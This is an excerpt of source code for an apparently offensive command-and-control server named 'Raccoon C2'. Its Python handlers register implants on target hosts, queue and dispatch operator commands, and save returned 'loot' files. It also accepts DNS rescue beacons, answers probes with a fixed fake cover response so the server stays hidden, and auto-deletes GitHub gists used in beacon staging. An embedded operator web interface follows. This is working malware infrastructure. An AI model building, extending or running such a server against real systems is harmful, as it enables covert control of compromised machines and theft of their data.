    # ── Beacon catch-all (handles any POST path) ──

    @app.route("/", methods=["POST"])
    @app.route("/<path:path>", methods=["POST"])
    def beacon_handler(path=""):
        try:
            body = request.get_json(silent=True)
            if not body:
                return _fake_response()

            payload = crypto.unwrap(body)
            if payload is None:
                return _fake_response()

            # Before the action dispatch, and by a dedicated key rather
            # than by a payload's shape: a rescue has no agent id and no
            # action, because neither fits in a DNS label beside the
            # record. See dns_rescue.WRAPPER_KEY for the arithmetic.
            if dns_rescue.WRAPPER_KEY in payload:
                return _handle_rescue(payload, crypto)

            # Before the action dispatch, like the rescue check above,
            # and answered with the cover response -- exactly as noise is,
            # which is what keeps a refusal from telling a prober that a
            # counter exists.
            if sequence_refused(payload):
                return _fake_response()

            action = payload.get("action", "")
            agent_id = payload.get("agent_id", "")

            req_meta = {
                "path": request.path,
                "user_agent": request.headers.get("User-Agent", ""),
                "headers": {k: v for k, v in request.headers
                            if k.lower() not in ("host", "content-length",
                                                  "connection")},
                "ts": _now(),
            }
            if agent_id and agent_id in agents:
                agents[agent_id]["_last_request"] = req_meta

            # The sweep's second driver, and the one that matters: a
            # check-in is the moment a stop could actually be delivered,
            # and it arrives whether or not a browser is open. Driven only
            # from `/state`, a channel whose last tab is gone was never
            # swept at all, and neither was one owed from before a restart.
            #
            # Wrapped, because nothing about this may change what a beacon
            # sees: a prober must not be able to tell that it ran.
            try:
                # A wider grace, not an abstention. This driver carries
                # no browser's heartbeat, and the first version drew the
                # conclusion that it must therefore not judge liveness at
                # all -- which made closing a browser the one way to leave
                # a channel up for ever, because this is the only driver
                # that arrives when no browser exists and the only moment a
                # stop can be delivered. `opshell.LAPSE_GRACE` carries the
                # reasoning for the number, and there is only one of them:
                # a second, tighter margin on this view's own poll was the
                # defect that followed, because a panel polling every two
                # seconds then retired a hidden tab's session.
                # Only a check-in. `register` and `result` arrive on the
                # same route, and a busy agent posts many results per
                # interval -- each one paying a relay round trip per owned
                # agent for a claim that cannot have changed since the last
                # one.
                if action == "beacon":
                    opshell_sweep()
            except Exception as exc:
                # Warning, not debug: this driver runs precisely when no
                # browser is open, so a failure here is the one nobody
                # would otherwise see.
                logger.warning("opshell: sweep on check-in failed: %s", exc)

            if action == "register":
                return _handle_register(payload, crypto)
            elif action == "beacon":
                return _handle_beacon(payload, crypto)
            elif action == "result":
                return _handle_result(payload, crypto, data_dir)
            else:
                return _fake_response()

        except Exception as e:
            logger.debug("Beacon handler error: %s", e)
            return _fake_response()

    return app


def _vnc_password_file(password: str):
    """`vncpasswd -f` output in a private directory, 0600 in a 0700 dir.

    Two things the old version got wrong, both of them with only the
    operator token. The password went through
    `bash -c "echo '<it>' | vncpasswd -f > /tmp/.vnc_pass_XXXX"`, so a
    password containing `'` was a command-injection primitive and the
    cleartext was in the process table for every user on this host to read
    with `ps`. And the file was never removed, in a world-readable
    directory, holding something `vncpasswd` turns back into the real
    password.

    So: no shell, the secret on standard input, and a directory of our own
    that the caller removes when the viewer exits. `mkdtemp` is 0700 by
    itself; the mode is set anyway, because this function's contract is the
    modes and not what its callees default to.
    """
    scratch = Path(tempfile.mkdtemp(prefix=".raccoon-vnc-"))
    os.chmod(scratch, 0o700)
    path = scratch / "passwd"
    try:
        done = subprocess.run(["vncpasswd", "-f"],
                              input=password.encode(),
                              stdout=subprocess.PIPE,
                              stderr=subprocess.PIPE, timeout=5)
        if done.returncode != 0 or not done.stdout:
            raise subprocess.SubprocessError(
                "vncpasswd -f exited %s" % done.returncode)
        # Opened owner-only from the start rather than chmod'ed after the
        # write: between the two there is a window in which the obfuscated
        # password is readable, and `os.umask` at the entry point is not a
        # guarantee this function may lean on.
        handle = os.open(str(path), os.O_WRONLY | os.O_CREAT | os.O_EXCL,
                         0o600)
        with os.fdopen(handle, "wb") as out:
            out.write(done.stdout)
    except BaseException:
        _drop_scratch(str(scratch))
        raise
    return path


def _drop_scratch(scratch) -> None:
    """Remove a scratch directory and everything in it, quietly."""
    if not scratch:
        return
    try:
        shutil.rmtree(scratch, ignore_errors=True)
    except Exception as exc:                        # pragma: no cover
        logger.debug("could not remove %s: %s", scratch, exc)


def _fake_response():
    return jsonify({"status": "ok", "version": "2.1.0"}), 200


def _as_int(value, default: int) -> int:
    """An agent-reported number as an int, or ``default`` if it is not one.

    Agents are not a trusted source of text: a string here would otherwise be
    rendered into the operator page and break the arithmetic in /api/agents.
    Accepts ints, floats and numeric strings alike (a float and its string
    form must not behave differently), truncating toward zero. Booleans,
    NaN, infinities and anything non-numeric give ``default``. The range is
    not checked: negative and zero values are stored as reported.
    """
    if isinstance(value, bool) or not isinstance(value, (int, float, str)):
        return default
    try:
        return int(value)
    except (ValueError, OverflowError):
        pass
    if isinstance(value, str):
        try:
            return int(float(value))
        except (ValueError, OverflowError):
            pass
    return default


# Rescues whose fingerprint matches no agent we know. Kept rather than
# dropped: a drop-box that never managed to register is the case with the
# least other evidence, and an operator staring at a silent fleet needs to
# see that *something* out there is stuck and why.
unattributed_rescues = []  # type: List[dict]

_RESCUE_UNATTRIBUTED_MAX = 50

_RESCUE_LEG_WORDS = {
    "not_attempted": "not tried",
    "answered": "answered",
    "unreachable": "unreachable",
    "refused": "connection refused",
    "timed_out": "timed out",
    "tls_failed": "TLS failed",
    "http_status": "HTTP %d",
    "auth_required": "wanted authentication",
    "bad_payload": "answered with something unreadable",
    "resolve_failed": "did not resolve (RCODE %d)",
    # The two a leg that needs a helper process has and no socket does.
    # Without them `_rescue_summary` renders both as "unknown" through the
    # fallback below, which would lose the carrier leg's single most
    # useful diagnostic: an implant that cannot reach anywhere and whose
    # fifth leg is missing its `gs-netcat` is telling an operator exactly
    # what to fix, and "GSOCKET: unknown" is telling them nothing.
    "binary_missing": "has no gs-netcat binary",
    "carrier_failed": "its gs-netcat did not come up",
}


def _rescue_summary(record: dict) -> str:
    """The record as a sentence, because a hex dump is not a diagnosis."""
    names = {value: key for key, value in dns_rescue.CLASSES.items()}
    parts = []
    for leg in dns_rescue.TRANSPORTS:
        klass, code = record[leg]
        word = _RESCUE_LEG_WORDS.get(names.get(klass, ""), "unknown")
        if "%d" in word:
            word = word % code
        elif code and klass == dns_rescue.CLASSES["http_status"]:
            word = "%s (%d)" % (word, code)
        elif code:
            word = "%s (%d)" % (word, code)
        parts.append("%s: %s" % (leg.upper(), word))
    extras = []
    if record["flags"] & dns_rescue.FLAG_PROXY_FOUND:
        extras.append("a proxy was found")
    if record["flags"] & dns_rescue.FLAG_DOT1X_SEEN:
        extras.append("802.1X seen")
    if record["flags"] & dns_rescue.FLAG_PORTAL_ANSWERED:
        extras.append("a captive portal answered")
    summary = "; ".join(parts)
    if extras:
        summary += ". " + ", ".join(extras) + "."
    return summary


def _handle_rescue(payload: dict, crypto: ServerCrypto):
    """A beacon with no upstream left, saying why.

    The payload arrives through the ordinary beacon socket and the ordinary
    `unwrap`, so nothing about decryption changes here. What is new is that
    it carries no agent id -- the id would not fit in a DNS label -- only
    two bytes of fingerprint, which are matched against the fleet.

    The reply is whatever an ordinary check-in would get, so the exchange
    tells a prober nothing about whether the record was understood.
    """
    blob = payload.get(dns_rescue.WRAPPER_KEY)
    if not isinstance(blob, str):
        return _fake_response()
    try:
        record = dns_rescue.unpack(base64.b64decode(blob))
    except Exception as exc:
        # The record came from a target. A version this server does not
        # know, or a wrong length, is refused rather than read
        # optimistically -- the struct would unpack and the result would be
        # a confident lie about which leg failed.
        logger.debug("rescue: unreadable record (%s)", type(exc).__name__)
        return _fake_response()

    stuck = {"summary": _rescue_summary(record),
             "dns_answered": bool(record["flags"]
                                  & dns_rescue.FLAG_DNS_ANSWERED),
             "fingerprint": record["fingerprint"],
             "at": _now()}
    names = {value: key for key, value in dns_rescue.CLASSES.items()}
    for leg in dns_rescue.TRANSPORTS:
        klass, code = record[leg]
        stuck[leg] = [names.get(klass, "unknown"), code]

    def _claim(agent_id, info):
        info["stuck"] = stuck
        answer = _handle_beacon({"agent_id": agent_id}, crypto)
        # After the check-in bookkeeping, not before. `_handle_beacon` sets
        # `last_channel = "http"` on every call, by design: it means "the
        # last contact came in over the agent socket", which it cannot tell
        # apart from the SMB and QUIC relays. A rescue is relayed over that
        # same socket, so it would be marked "http" -- and this handler's
        # own `last_channel = "dns"`, written one line earlier, was wiped
        # out before anyone could read it. The interface then showed "http"
        # for a beacon whose only working leg was DNS, which is the exact
        # situation this channel exists for.
        info["last_channel"] = "dns"
        return answer

    # Two passes, and the order is the whole design. A fleet name is the
    # stronger signal -- a beacon can only stamp one if this server told it
    # that name in a registration reply -- so it is tried across the whole
    # fleet before any implant id is considered. Two bytes of fingerprint
    # collide once in 65536, and offering a second candidate per agent
    # doubles that; when both kinds match, the name wins.
    for agent_id, info in agents.items():
        if dns_rescue.fingerprint(agent_id) == record["fingerprint"]:
            return _claim(agent_id, info)

    # The implant id, because a beacon often cannot know its fleet name.
    # `_agent_id` is set in exactly one place -- the HTTPS registration
    # reply -- and no other transport sends `action=register`, so a process
    # whose HTTPS leg was down throughout its life stamps its implant id
    # instead. That id is stable per host, so the agent record from an
    # earlier process is still here holding it in `info["id"]`, and the
    # operator was being told nobody could claim a host the server could
    # name. `_handle_beacon` and `_handle_register` both already resolve an
    # implant id this way; this path was the one that did not.
    #
    # An empty id identifies nobody: `fingerprint("")` is a fixed value, so
    # a record carrying no id would otherwise claim every rescue sent by a
    # beacon that had not yet learned who it was.
    for agent_id, info in agents.items():
        implant_id = info.get("id") or ""
        if (implant_id
                and dns_rescue.fingerprint(implant_id)
                == record["fingerprint"]):
            return _claim(agent_id, info)

    # No agent id here: the record carries a fingerprint and leg codes,
    # never a string from the target, so the summary is safe to log whole.
    _log_event("RESCUE", "A stuck beacon nobody can claim (fingerprint "
               "%04x) says: %s" % (record["fingerprint"], stuck["summary"]))
    unattributed_rescues.append(stuck)
    del unattributed_rescues[:-_RESCUE_UNATTRIBUTED_MAX]
    return _fake_response()


def _handle_register(payload: dict, crypto: ServerCrypto):
    implant_id = payload.get("id", "")

    for aid, info in agents.items():
        if info.get("id") == implant_id:
            # A re-registration is a new beacon process, so whatever the
            # old one last said about its tunnel child is about a child
            # that no longer exists. `info.update` would have kept it.
            info.pop("tunnel", None)
            info.update({
                "hostname": payload.get("hostname", ""),
                "os": payload.get("os", ""),
                "arch": payload.get("arch", ""),
                "user": payload.get("user", ""),
                "pid": _as_int(payload.get("pid"), 0),
                "interval": _as_int(payload.get("interval"), 300),
                "local_ips": payload.get("local_ips", []),
                "caps": _clean_caps(payload),
                "uplink_iface": payload.get("uplink_iface"),
                "last_seen": _now(),
                "_last_seen_ts": time.time(),
                # A re-registration is a contact over the agent socket too,
                # so it clears any DNS mark the same way a check-in does.
                "last_channel": "http",
            })
            resp = crypto.wrap({"success": True, "agent_id": aid})
            _cleanup_pending_gists()
            logger.info("Agent re-registered: %s (%s)", aid, payload.get("hostname"))
            _log_event("RECONNECT", f"{payload.get('user', '?')}@{payload.get('hostname', '?')} "
                       f"pid={payload.get('pid')} os={payload.get('os', '?')}",
                       agent_id=aid)
            return jsonify(resp)

    agent_id = _assign_name()
    agents[agent_id] = {
        "id": implant_id,
        "agent_id": agent_id,
        "last_channel": "http",
        "hostname": payload.get("hostname", ""),
        "os": payload.get("os", ""),
        "arch": payload.get("arch", ""),
        "user": payload.get("user", ""),
        "pid": _as_int(payload.get("pid"), 0),
        "interval": _as_int(payload.get("interval"), 300),
        "local_ips": payload.get("local_ips", []),
        "proxy_mode": payload.get("proxy_mode", ""),
        "proxy_active": payload.get("proxy_active", ""),
        "uptime": _as_int(payload.get("uptime"), 0),
        "caps": _clean_caps(payload),
        "uplink_iface": payload.get("uplink_iface"),
        "registered": _now(),
        "last_seen": _now(),
        "_last_seen_ts": time.time(),
    }
    task_queues[agent_id] = []
    history[agent_id] = []

    logger.info("New agent registered: %s (%s @ %s)",
                agent_id, payload.get("user"), payload.get("hostname"))
    _log_event("REGISTER", f"New agent {payload.get('user', '?')}@{payload.get('hostname', '?')} "
               f"os={payload.get('os', '?')} arch={payload.get('arch', '?')} pid={payload.get('pid')}",
               agent_id=agent_id)

    resp = crypto.wrap({"success": True, "agent_id": agent_id})
    _cleanup_pending_gists()
    return jsonify(resp)


def _cleanup_pending_gists():
    if not _pending_gists:
        return
    for gist_id in list(_pending_gists.keys()):
        t = threading.Thread(target=_do_delete_gist, args=(gist_id,), daemon=True)
        t.start()


def _do_delete_gist(gist_id):
    try:
        r = subprocess.run(
            ["gh", "gist", "delete", gist_id, "--yes"],
            capture_output=True, text=True, timeout=15,
        )
        if r.returncode == 0:
            _log_event("BEACON-GIST", f"Auto-deleted gist {gist_id} (agent connected)")
        else:
            _log_event("BEACON-GIST", f"Failed to auto-delete gist {gist_id}: {r.stderr.strip()}")
    except Exception as e:
        _log_event("BEACON-GIST", f"Auto-delete error for {gist_id}: {e}")
    _pending_gists.pop(gist_id, None)


def _take_tasks(queue: list, limit: int) -> list:
    """Remove and return up to `limit` tasks, operator-lane tasks first.

    This is deliberately not queue.pop(0): an operator typing a command must
    not wait behind a backlog the agent queued. Each lane stays FIFO, and a
    queue holding only operator tasks (every queue today) yields exactly what
    pop(0) did. A task with no "lane" key counts as operator, because a
    KeyError here would fail the check-in of every beacon.
    """
    operator = [t for t in queue if t.get("lane", "operator") != "agent"]
    agent = [t for t in queue if t.get("lane", "operator") == "agent"]
    taken = (operator + agent)[:limit]
    taken_ids = {id(t) for t in taken}
    queue[:] = [t for t in queue if id(t) not in taken_ids]
    return taken


def _resolve_agent(identifier: Optional[str]) -> Optional[str]:
    """Map an agent name or an implant id onto the fleet key, or None.

    Two identifiers name the same beacon. The fleet is keyed by the
    assigned name (`raccoon-bandit`), and `info["id"]` holds the implant id
    the client generated for itself. A check-in carries both, but only
    after the server has answered a registration and told the client its
    name.

    Over DNS it never learns one: `_beacon_dns` sends
    `self._agent_id or self._implant_id`, and nothing on that channel
    carries a name back. So for a DNS-only beacon the implant id is the
    only identifier that will ever arrive, and accepting just names would
    make the tasking route unreachable for every real client.
    """
    if not identifier:
        return None
    if identifier in agents:
        return identifier
    for aid, info in agents.items():
        if info.get("id") == identifier:
            return aid
    return None


def _handle_beacon(payload: dict, crypto: ServerCrypto):
    agent_id = payload.get("agent_id")
    if not agent_id:
        # Deliberately not `_resolve_agent`, which also accepts an agent
        # name. Here only an implant id may identify a beacon, and widening
        # that as a side effect of adding a DNS route would change how the
        # whole fleet is identified for no gain -- a check-in that knows
        # its name sends it in `agent_id` and never reaches this branch.
        for aid, info in agents.items():
            if info.get("id") == payload.get("id"):
                agent_id = aid
                break

    if agent_id and agent_id in agents:
        agents[agent_id]["last_seen"] = _now()
        agents[agent_id]["_last_seen_ts"] = time.time()
        # Overwritten on every check-in, not only set once. A beacon with
        # DNS as a fallback would otherwise keep the mark for ever and the
        # interface would warn about a limit that no longer applies. This
        # says "the last contact came in over the agent socket", which
        # covers HTTPS and the SMB and QUIC relays alike -- the server
        # cannot tell those three apart.
        agents[agent_id]["last_channel"] = "http"
        agents[agent_id]["uptime"] = _as_int(payload.get("uptime"), 0)
        agents[agent_id]["interval"] = _as_int(
            payload.get("interval"), agents[agent_id].get("interval", 300))
        if payload.get("local_ips"):
            agents[agent_id]["local_ips"] = payload["local_ips"]
        if payload.get("proxy_mode"):
            agents[agent_id]["proxy_mode"] = payload["proxy_mode"]
        if payload.get("proxy_active"):
            agents[agent_id]["proxy_active"] = payload["proxy_active"]
        if payload.get("c2_profile") is not None:
            agents[agent_id]["c2_profile"] = payload["c2_profile"]
        if payload.get("tunnel") is None and "tunnel" in agents[agent_id]:
            # An absent key is authoritative: the beacon leaves it out
            # when *this process* has never started a child
            # (`beacon.py:5304`). Keeping the last report instead meant a
            # target reboot left a dead `running: True` behind for ever --
            # the view showed the channel open, `/open` never queued
            # another start for that agent, and the close never settled, so
            # stale ownership could later stop a teammate's pivot.
            del agents[agent_id]["tunnel"]
        if isinstance(payload.get("tunnel"), dict):
            # The beacon has been sending this since the tunnel feature
            # shipped (`beacon.py:5309`) and nothing stored it. The
            # operator shell's whole second source for "is a channel still
            # up" reads it: without this the fallback that was supposed to
            # cover a relay outage was never true in production, and every
            # test that exercised it set the field by hand.
            agents[agent_id]["tunnel"] = payload["tunnel"]

        dispatched = _dispatch_for(agent_id)
        if dispatched is not None:
            return jsonify(crypto.wrap(dispatched))

    return jsonify(crypto.wrap({}))


def _dispatch_for(agent_id: str) -> Optional[dict]:
    """Take this agent's next tasking off the queue, or None if there is none.

    Shared by the beacon check-in and the listener tasking route, so the
    two cannot drift: both mark the task dispatched, both log it, and both
    remove it from the queue. A second copy would stay in step for a month
    and then quietly stop.
    """
    queue = task_queues.get(agent_id, [])
    if not queue or agent_id not in agents:
        # The agent record is read below for its capabilities, so an id
        # with a queue but no record would raise. Neither caller can reach
        # that today -- both check first -- but a function that crashes
        # when its caller forgets is a worse contract than one that
        # returns nothing. A mutation check is what made the dependency
        # visible.
        return None
    batching = "batch" in (agents[agent_id].get("caps") or [])
    tasks = _take_tasks(queue, BATCH_MAX if batching else 1)
    for task in tasks:
        task["status"] = "dispatched"
        task["dispatched"] = _now()
        # The task dict itself is off the queue and nothing reads it again,
        # which made the two lines above a dead write; this is the copy that
        # /api/tasks/<id> answers from.
        dispatches[task["id"]] = task["dispatched"]
        logger.info("Dispatching task %s (%s) to %s",
                    task["id"], task["cmd"], agent_id)
        _log_event("DISPATCH", f"cmd={task['cmd']} args={task.get('args','')} "
                   f"task_id={task['id']}", agent_id=agent_id)
    while len(dispatches) > DISPATCHES_MAX:
        dispatches.pop(next(iter(dispatches)))
    return {"tasks": tasks} if batching else tasks[0]


def _handle_result(payload: dict, crypto: ServerCrypto, data_dir: Path):
    task_id = payload.get("task_id", "")
    agent_id = payload.get("agent_id", "")
    # A non-string names nothing, which is `_named`'s rule from the
    # operator side of this file applied to the side a key holder
    # reaches. Measured before this guard existed, ten shapes of
    # `agent_id` produced four behaviours: a truthy unhashable (`["x"]`)
    # raised on `agent_id in history` below and the catch-all answered the
    # cover response -- which *Known limits* recorded -- while a falsy one
    # (`[]`, `{}`) was **written**, storing a result under an id nothing
    # can ever look up, and answering cover anyway. So the operator saw no
    # result and the server held one.
    #
    # Refused rather than coerced to "": an empty string is a shape a
    # payload can legitimately carry, and the bookkeeping it gets is a
    # different deferred minor's territory. This settles only the
    # non-strings, and settles them identically, because six shapes
    # answered six ways are an oracle in themselves.
    if not isinstance(agent_id, str):
        return _fake_response()
    status = payload.get("status", "unknown")
    output = payload.get("output", "")
    data = payload.get("data")

    if task_id in results:
        # Written once. A holder of the key can re-encrypt a captured
        # result, which the envelope cache above cannot see, and before
        # this the resubmission overwrote the recorded output for that task
        # and wrote its loot file again. A beacon has no reason to send a
        # second result for one task: the task left the queue when it was
        # dispatched, and if an acknowledgement was lost the server already
        # holds what the retry carries.
        #
        # Refused before the bookkeeping, not after, because the history
        # rewrite and the loot write are the two things that mattered. The
        # answer is the same ack an acceptance gets -- this route must not
        # let a prober tell its outcomes apart.
        logger.warning("Refused a second result for task %s from %s",
                       repr(task_id[:64]) if isinstance(task_id, str)
                       else task_id, repr(str(agent_id)[:64]))
        return jsonify(crypto.wrap({"ack": True}))

    results[task_id] = {
        "task_id": task_id,
        "agent_id": agent_id,
        "status": status,
        "output": output,
        "data": data,
        "received": _now(),
    }

    if agent_id in history:
        for entry in history[agent_id]:
            if entry.get("task_id") == task_id:
                entry["status"] = status
                entry["output"] = output
                break

    if agent_id in agents:
        agents[agent_id]["last_seen"] = _now()
        agents[agent_id]["_last_seen_ts"] = time.time()

    logger.info("Result from %s task %s: %s (%d bytes)",
                agent_id, task_id, status, len(output))

    cmd_name = ""
    if agent_id in history:
        for entry in history[agent_id]:
            if entry.get("task_id") == task_id:
                cmd_name = entry.get("cmd", "")
                break
    _log_event("RESULT", f"cmd={cmd_name} task_id={task_id} status={status} "
               f"output_len={len(output)}", agent_id=agent_id)

    _save_state(data_dir)

    if data and data.get("data"):
        is_loot = data.get("loot", False)
        sub = "loot" if is_loot else "downloads"
        # Every outcome below, written or refused, falls through to the same
        # ack: this route must not let a prober tell them apart. The payload
        # is decoded before the registry is consulted so that undecodable
        # data fails identically for a known and an unknown agent.
        try:
            content = base64.b64decode(data["data"])
        except (ValueError, TypeError):
            content = None
            logger.warning("Refused %s write from %r: data is not base64",
                           sub, agent_id)
        dl_dir = None
        if content is not None:
            dl_dir = _agent_file_dir(data_dir, sub, agent_id)
            if dl_dir is None:
                logger.warning("Refused %s write for unknown or unsafe "
                               "agent %r", sub, agent_id)
        if dl_dir is not None:
            dl_dir.mkdir(parents=True, exist_ok=True)
            filename = _flat_filename(data.get("filename") or f"{task_id}.bin")
            ts = time.strftime("%Y%m%d-%H%M%S")
            stored_name = f"{ts}_{filename}"
            (dl_dir / stored_name).write_bytes(content)
            logger.info("%s saved: %s/%s", sub.title(), agent_id, stored_name)
            category = "LOOT" if is_loot else "DOWNLOAD"
            _log_event(category,
                       f"file={stored_name} saved to {dl_dir / stored_name}",
                       agent_id=agent_id)

    return jsonify(crypto.wrap({"ack": True}))


def _agent_file_dir(data_dir: Path, sub: str, agent_id) -> Optional[Path]:
    """The directory an agent's files go in, or None if it may not have one.

    Agent IDs are server-generated and held in ``agents``; the one in a result
    is whatever the sender wrote, so only a registered one is accepted. The
    containment check runs on the *resolved* path: an absolute component
    discards the base in ``base / x``, and ``..`` and symlinks only show their
    effect after resolution. The directory must be exactly one level under
    ``data_dir/sub`` and carry the agent's own name.
    """
    if not isinstance(agent_id, str) or agent_id not in agents:
        return None
    base = (data_dir / sub).resolve()
    candidate = (base / agent_id).resolve()
    if candidate.parent != base or candidate.name != agent_id:
        return None
    return candidate


def _flat_filename(raw) -> str:
    """An agent-supplied file name reduced to a basename of plain characters.

    Everything up to the last path separator (either kind) is dropped, any
    character outside ``[A-Za-z0-9._-]`` becomes ``_``, and leading dots go so
    the result is never ``.`` or ``..`` or hidden.
    """
    name = re.split(r"[\\/]", str(raw))[-1]
    name = re.sub(r"[^A-Za-z0-9._-]", "_", name).lstrip(".")
    return name[:100] or "file.bin"


# ── Operator HTML (embedded) ──

_OPERATOR_HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Raccoon C2</title>
<!-- A real file, so the tab is right before any script runs and stays
     right if one fails. The animation below replaces this href with
     frames it draws; the id is how it finds it. -->
<link id="favicon" rel="icon" type="image/png" sizes="64x64"
      href="/static/favicon-64.png">
<link rel="icon" type="image/png" sizes="32x32" href="/static/favicon-32.png">
<link rel="icon" type="image/png" sizes="16x16" href="/static/favicon-16.png">
<link rel="apple-touch-icon" href="/static/favicon-128.png">
<!-- The vendored terminal, pinned by hash in static/VENDOR.md. The script
     is deferred, because the operator shell is opened from the header and
     nothing on first paint needs it; the stylesheet is not, and saying so
     is cheaper than a wrong comment on 7 KB served locally. -->
<link rel="stylesheet" href="/static/xterm.css">
<script src="/static/xterm.js" defer></script>
<style>
*{margin:0;padding:0;box-sizing:border-box}
:root{
  --bg:#070910;
  /* The surfaces are glass, not paint. Until 2026-12-01 --surface was
     rgba(10,14,22,0.94) -- 94% opaque -- so the wallpaper underneath was
     loaded, scaled and then covered everywhere except the 8px gutter
     around the operator-shell card. Three tones, by what they carry:
       --surface   a pane the eye passes over: header, sidebar, agent
                   header, toasts, dropdown panels, the shell card
       --surface2  something raised above a pane: a menu, a pill, a row
       --sunken    something READ: the terminal, a code block, a log.
                   The darkest of the three on purpose -- this is the one
                   that has to win against a photograph of fur.
     --glass is the blur itself, declared once so no pane blurs
     differently from its neighbour, and --glass-strong is for the
     overlay scrims, which sit over the whole page at once. Both are
     always written with -webkit-backdrop-filter beside them: the
     browser floor is Safari 14.1, where the unprefixed property does
     nothing. */
  --surface:rgba(11,15,23,0.58);--surface2:rgba(19,25,36,0.72);
  --sunken:rgba(4,6,11,0.72);
  /* A fourth tone, for what FLOATS above a pane: menus, dropdowns, the
     map's host card. It is nearly opaque, and that is not a lapse in the
     glass. An element with a backdrop-filter is a *backdrop root*: a
     descendant's own backdrop-filter then samples only what is painted
     behind it inside that root, which for a menu hanging below its bar is
     nothing at all. Measured in the browser on 2026-12-01: the action
     group menu, translucent at --surface2 inside the blurred action bar,
     had the terminal's `uname -a` output running straight through its
     rows. So a floating surface carries its own opacity, and keeps the
     border, radius and shadow that say it is above and not behind. */
  --raised:rgba(13,17,26,0.97);
  --glass:saturate(135%) blur(16px);
  --glass-strong:saturate(120%) blur(26px);
  --hair:rgba(255,255,255,0.07);
  --red:#ff1a1a;--red-dim:#991111;--red-glow:rgba(255,26,26,0.4);
  /* The second accent, and where it comes from. The raccoon in the
     artwork wears a beret, and the beret is olive: sampled over
     static/logo.gif and static/wallpaper.jpg, its dominant tone is
     #4a5a40, which is hsl(98,15%,32%). That tone cannot carry 11px text
     on glass, so --olive is the same hue lifted to hsl(95,30%,55%), and
     --olive-deep is the measurement itself, kept for fills. One job in
     this page: the agent action groups and what they open. */
  --olive:#87af6a;--olive-dim:#536f3e;--olive-deep:#4a5a40;
  --olive-glow:rgba(135,175,106,0.32);
  /* A fourth accent, and where it comes from. It is not sampled off the
     artwork, because what it is for is not in the artwork: the tunnel
     console crowns the drop-box -- the endpoint with no beacon above it,
     usually on the operator's own hardware implant -- and a crown is
     heraldic gold. #d4af37 is that metal, hsl(46,65%,52%), which carries
     11px type on glass; --gold-dim is the same metal darkened to
     hsl(44,60%,34%), low enough to be an edge beside the table's
     hairlines rather than a second highlight.
     One job in this page: the drop-box's row and its card in the tunnel
     console.
     Fourth, not third, and the count is corrected here because what it
     was wrong about matters. This page already spends #ffd700 -- pure
     gold, as a literal rather than a variable -- in seven places, on
     highlight and on selection: .log-cat.TASK, .proc-beacon-info,
     .proc-beacon, .proc-tag.beacon, .ns-tag.highlight, the `low`
     severity badge, and the pivot map's Selected node. So gold in this
     page already means highlight, selection, task and low severity, and
     there were two confusions available here rather than one.
     The second is --yellow:#ffcc00, this page's warning colour -- a
     missing shell port range, an overdue beacon, a process that cannot
     be asked. A crown drawn in that would say the drop-box is something
     that has gone wrong, so deliberately not it.
     The first is #ffd700 itself, five degrees of hue from #d4af37.
     --gold is the darker, browner metal and is reserved for the
     drop-box; the bright one stays the page's highlight and selection.
     What keeps them apart is not the five degrees -- it is that the two
     never share a surface: nothing the tunnel console draws wears any of
     those classes, so no row, card or table shows both golds at once.
     `test_the_two_golds_never_share_a_surface` holds that for the five
     that are stylesheet rules; the remaining two are inline JavaScript
     values -- `EDR_SEV_COLORS.low` and the pivot map's Selected node --
     which that fence does not read, and which belong to the Nmap badge
     list and the pivot map and so are nowhere near this table. And the
     crown carries a drawing and the card prints the word, so a reader
     who cannot tell the hues apart is not reading the colour anyway. */
  --gold:#d4af37;--gold-dim:#8a6f23;
  --green:#33ff33;--green-dim:#1a8c1a;--yellow:#ffcc00;--orange:#ff6600;
  --text:#d0d4dc;--text2:#6b7080;--border:rgba(255,26,26,0.15);
  --mono:'Cascadia Code','Fira Code','JetBrains Mono','Courier New',monospace;
  --sans:system-ui,-apple-system,sans-serif;
  /* Five names the page already read without ever defining them. A
     declaration that reads an undefined custom property with no fallback
     is invalid at computed-value time and silently dropped, so until
     2026-11-25 `background:var(--bg2)` painted nothing in nine rules and
     the panels' intro paragraphs, written as `color:var(--dim)`, rendered
     at full brightness. Measured page-wide: 32 such reads.

     Each value is taken from the page rather than invented:
       --bg2/--bg3  the raised and hover tones `.log-controls button`
                    already uses literally
       --blue       what its own fallback states at `.fd-btn.up`
       --dim        secondary text, which is what `--text2` is for
       --font       the body's family, so the one rule reading it keeps
                    exactly the look it had while the declaration was
                    being dropped */
  --bg2:rgba(255,255,255,0.04);--bg3:rgba(255,255,255,0.08);
  --blue:#42a5f5;--dim:var(--text2);--font:var(--sans);
}
html,body{height:100%;overflow:hidden;font-family:var(--sans);color:var(--text);background:var(--bg)}
body{
  background-image:url('/static/wallpaper.jpg');
  background-size:cover;background-position:center;background-attachment:fixed;
}
body::after{
  content:'';position:fixed;inset:0;
  /* The panes are translucent now, so the darkening they used to do for
     themselves happens once, here, underneath all of them. Measured in
     the browser against the terminal's own glass, which is the hardest
     surface on the page to read: 0.35->0.55 left `ls -la` output sitting
     on fur. */
  background:linear-gradient(180deg,rgba(7,9,16,0.58) 0%,rgba(7,9,16,0.80) 100%);
  pointer-events:none;z-index:0;
}
#app{position:relative;z-index:1;display:flex;flex-direction:column;height:100vh}

/* The icons.
   One inline <svg> sprite at the top of <body> holds a <symbol> per
   drawing; every site references it with <use href="#i-NAME">, so the
   static markup and the markup the script builds share one copy of each
   path. They are drawn in this repository -- 24x24, 1.6 stroke, round
   caps and joins -- and they take `currentColor`, which is the whole
   reason they replaced the emoji: an emoji is painted by the host's
   emoji font in whatever colour that font chose, so the page's red and
   its 11px type had no say over 150 glyphs. */
#icon-sprite{position:absolute;width:0;height:0;overflow:hidden}
.ico{
  width:1em;height:1em;flex:none;vertical-align:-0.14em;
  stroke:currentColor;fill:none;overflow:visible;
}

/* The tick boxes, radios and sliders.
   Thirty-two controls -- 27 tick boxes and 5 radios, in the beacon
   generator, the AV-enumeration, Responder, RelayKing and RDP dialogs
   and the NetExec host picker -- and until 2026-12-05 the whole page
   said about them only `accent-color`, in three rules. `accent-color`
   tints a box that is already ticked and leaves an unticked one exactly
   as light as the browser drew it, so the middle of the beacon
   generator's darkened glass held four white squares and a light grey
   slider track. Read off `02_beacon_generator.png`, not guessed.
   One rule for all of them, page-wide and unscoped: a tick box is a
   tick box, and a rule per dialog is precisely how thirty-two controls
   went a month without one.
   `-webkit-appearance` beside `appearance`, as everywhere in this sheet:
   the floor is Safari 14.1, where the unprefixed property does nothing
   and the control would stay native.
